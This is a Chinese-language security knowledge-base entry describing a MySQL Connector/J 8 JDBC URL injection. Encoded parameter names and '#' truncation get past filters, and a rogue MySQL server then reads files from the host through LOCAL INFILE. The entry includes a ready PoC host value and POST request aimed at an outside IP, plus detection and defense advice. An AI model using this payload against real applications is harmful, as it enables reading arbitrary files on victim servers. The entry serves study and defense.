---
id: web-java-deser-jdbc-mysql-address-list-encoded-param-fileread
title: 'MySQL Connector/J 8 address 列表 JDBC URL：参数名编码 + # 截断绕过校验，连伪 MySQL 服务端 LOCAL INFILE 读文件'
type: scenario
domain: web
path: web/java/deserialization
technique: jdbc-mysql-address-list-encoded-param-fileread
tags:
- java
- jdbc
- mysql
- connector-j
- url-parser
- filter-bypass
- url-encoding
- local-infile
- arbitrary-file-read
- malicious-server
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1046
  verified_at: '2026-12-10T16:38:55+08:00'
  notes: 已对照原文sujava节核对：ADDRESS列表语法、参数名URL编码、井号截断追加安全参数、fileread_伪服务端LOCAL INFILE读文件与原文URL及请求体一致；已修正入库时被YAML注释截断的标题；未复跑
url: /docs/web/java/deserialization/web-java-deser-jdbc-mysql-address-list-encoded-param-fileread/
draft: false
kb_aliases:
- jdbc:mysql ADDRESS 括号语法
- address=(host=..)(port=..) JDBC URL
- allowLoadLocalInfileInPath=/
- fileread_ 伪 MySQL 读文件
- 高版本驱动 JDBC URL 文件读取
- JDBC URL 参数名 URL 编码绕过
---

## 一句话结论

高版本 MySQL 驱动已不能靠 `autoDeserialize` 打反序列化时，只要应用把可控字段拼进 `jdbc:mysql://` URL，仍可用 Connector/J 8 的 `ADDRESS=(host=..)(port=..)(...)(key=value)` address 列表语法把恶意主机和整套连接属性塞进 authority：参数名整体 URL 编码绕过关键字黑名单，host 末尾的 `#` 截断应用追加的安全参数，使 `allowLoadLocalInfile`/`allowUrlInLocalInfile`/`allowLoadLocalInfileInPath`/`maxAllowedPacket` 生效；目标连上伪 MySQL 服务端后由服务端发起 LOCAL INFILE 请求，即可读取应用主机上的文件。

## 原理

- **入口**：原文的 `/jdbc` 接口接收 `host`、`port`、`database`、`extraParams`、`username`、`password` 等参数，服务端把它们拼成 `jdbc:mysql://{host}:{port}/{database}?...` 形式并建连，其中 `host` 完全可控。
- **address 列表语法**：Connector/J 8 的连接串 authority 支持 `ADDRESS=(host=x)(port=3306)(database=test)(user=..)(key=value)...` 这种多主机/复制地址列表写法，括号内的键值对会被解析成连接属性（`address=` 大小写不敏感）。因此 `user` 与各类危险属性不必出现在 `?` 查询串里，只检查 `?` 后参数的防护完全看不到它们。
- **参数名编码**：`(%61%6c%6c%6f%77%4c%6f%61%64%4c%6f%63%61%6c%49%6e%66%69%6c%65=true)` 解码后是 `allowLoadLocalInfile=true`；驱动在解析属性时会对参数名与值做 URL 解码，而按原始字符串做 `contains`/关键字黑名单的校验不命中编码形式。
- **`#` 截断**：URL 中 `#` 之后是 fragment，驱动解析连接串到此为止。原文完整 URL 在可控部分之后还跟着 `?autoDeserialize=false&allowUrlInLocalInfile=false&allowLocalInfile=false&allowLoadLocalInfile=false` 这类追加的安全参数，host 里放入 `#` 后这些参数整体被丢弃，前面注入的危险属性生效。
- **文件读取面**：连接伪 MySQL 服务端后，`allowLoadLocalInfile=true` 允许客户端按服务端指令读取本地文件；`allowUrlInLocalInfile=true` 允许服务端给 URL 形式的文件名；`allowLoadLocalInfileInPath=/`（8.0.22+ 属性）把可读目录放开到全盘；`maxAllowedPacket` 调大传输上限。伪服务端（如 rogue mysql server 一类工具）完成握手后发 0xFB LOCAL INFILE 请求，客户端读取文件内容上传。
- **username 约定**：原文 `user=fileread_file:///.`（编码形式 `fileread_file%3A%2F%2F%2F.`），`fileread_` 前缀是伪服务端工具约定的「读文件」指令，前缀后是待读取的文件路径/file URL，服务端据此决定 LOCAL INFILE 请求的路径。
- **为什么成立**：防护假设「参数只出现在 `?` 后、且以明文关键字出现」，而驱动语法允许参数出现在括号 address 列表中、并会对编码后的键值解码；两套解析不一致导致黑名单和追加参数都失效。文件读取与反序列化是两条独立利用面，驱动版本再高也仍受本地文件加载能力影响。

## 触发条件

- Java 应用存在把用户输入拼接为 MySQL JDBC URL 的入口（连接测试、数据源配置、自定义 /jdbc 接口等）。
- 底层为 MySQL Connector/J 8.x（原文环境；高版本不能打 `autoDeserialize` 反序列化不代表文件读取面关闭）。
- 防护只做明文关键字黑名单、朴素 `?` 查询串检查或在 URL 末尾追加安全参数，未在驱动解析后按最终属性白名单校验。
- 目标可出网访问攻击者的伪 MySQL 服务端；驱动版本支持 address 列表语法与 `allowLoadLocalInfileInPath`（8.0.22+）。

## 利用步骤

1. 在攻击机启动伪 MySQL 服务端（如 rogue-mysql-server 类工具），按工具约定准备待读文件（username 的 `fileread_` 前缀指定路径）。
2. 构造 host 值：`ADDRESS=(host=<attacker>)(port=3306)(database=test)(user=fileread_file%3A%2F%2F%2F.)(` + 编码后的 `allowLoadLocalInfile=true`/`allowLoadLocalInfileInPath=/`/`allowUrlInLocalInfile=true`/`maxAllowedPacket=655360` + `)  #/test`
3. 把该值作为 host 提交，其它参数随意：`host=...&port=3306&database=test&extraParams={}&username=test&password=root`。拼接后的完整 URL 中 `#` 之后的 `:3306/test?...` 与追加安全参数全部被忽略。
4. 服务端发起连接；伪服务端日志出现读文件请求与文件内容，或通过报错顺序确认连接已落到攻击者服务端。

## PoC

原文的核心 host 值（保留编码形式，解码后可读）：

```text
ADDRESS=(host=60.205.138.120)(port=3306)(database=test)(user=fileread_file%3A%2F%2F%2F.)(%61%6c%6c%6f%77%4c%6f%61%64%4c%6f%63%61%6c%49%6e%66%69%6c%65=true)(%61%6c%6c%6f%77%4c%6f%61%64%4c%6f%63%61%6c%49%6e%66%69%6c%65%49%6e%50%61%74%68=%2F)(%61%6c%6c%6f%77%55%72%6c%49%6e%4c%6f%63%61%6c%49%6e%66%69%6c%65=true)(%6d%61%78%41%6c%6c%6f%77%65%64%50%61%63%6b%65%74=655360)  #/test
```

提交示例：

```text
POST /jdbc
host=ADDRESS=(host=60.205.138.120)(port=3306)(database=test)(user=fileread_file%3A%2F%2F%2F.)(%61%6c%6c%6f%77%4c%6f%61%64%4c%6f%63%61%6c%49%6e%66%69%6c%65=true)(%61%6c%6c%6f%77%4c%6f%61%64%4c%6f%63%61%6c%49%6e%66%69%6c%65%49%6e%50%61%74%68=%2F)(%61%6c%6c%6f%77%55%72%6c%49%6e%4c%6f%63%61%6c%49%6e%66%69%6c%65=true)(%6d%61%78%41%6c%6c%6f%77%65%64%50%61%63%6b%65%74=655360)  #/test&port=3306&database=test&extraParams={}&username=test&password=root
```

原文给的是本地 DriverManager 测试 URL 与接口请求两组形态；文件读取依赖伪服务端实现，原文未展示回传的文件内容。

## 变体与关联

- 逗号式括号 host-info（`(host=..,port=..,autoDeserialize=true,...)`、无 `?` 使过滤直接跳过）：[[web-java-component-inlong-cve-2024-26579-jdbc-parenthesis-url-bypass]]。
- `?` 查询串形式的参数名编码与 `#` 截断（Connector/J 5.1.x/8.0.x 差异矩阵、`allowLoadLocalInfileInPath` 引入版本）：[[web-java-component-jdbc-mysql-param-injection-version-bypass-local-infile-read]]；编码键名绕过 `contains` 黑名单的产品实例：[[web-java-component-dataease-cve-2024-23328-jdbc-url-encoded-blacklist-bypass-local-infile-read]]。
- username 参数走私与 `fileread_` 伪服务端读文件：[[web-java-component-jdbc-mysql-default-local-infile-filter-bypass]]；伪服务端协议细节：[[defense-incident-response-mysql-rogue-server-local-infile-client-file-read]]。
- 边界：应用若用 `Properties` 预置安全值并禁止 URL 覆盖、或在驱动解析后按属性白名单校验、或地址拼接禁止 `#`/括号字符，则本手法不成立；伪服务端工具对 `fileread_` 后路径格式的解析以具体实现为准。

## 检测与防御

- 检测：JDBC URL 或数据源参数中出现 `ADDRESS=(`、编码后的参数名（`%61%6c...`）、`allowLoadLocalInfileInPath`、`fileread_`、`#` 片段；应用主机向非预期地址发起 MySQL 握手；随后出现 LOCAL INFILE 请求流量。
- 防御：数据源由服务端固定配置，不接受用户拼接连接串；必须允许输入时，在驱动解析后按属性白名单校验（键与值都先 URL 解码），显式 `Properties` 关闭 `allowLoadLocalInfile`/`allowUrlInLocalInfile`/`allowLoadLocalInfileInPath`；升级 Connector/J；限制应用出网到白名单数据库。
